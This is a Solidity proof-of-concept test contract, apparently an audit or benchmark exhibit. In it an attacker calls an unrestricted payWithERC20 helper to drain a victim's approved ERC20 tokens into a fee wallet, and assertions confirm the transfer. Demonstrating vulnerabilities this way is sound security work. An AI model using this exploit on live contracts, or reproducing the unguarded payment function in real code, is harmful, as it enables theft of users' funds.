// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9113_L05_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Owner configures the payment token and a 1-token (18-decimal) create cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);

        // Victim funds and approves the protocol (max approval is common practice).
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker directly invokes the unrestricted payment helper to pull 1e18.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1e18, victim, FEE_WALLET);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 1e18, "victim not overcharged");
        assertEq(mockToken.balanceOf(FEE_WALLET), 1e18, "fee wallet not credited");
    }
}
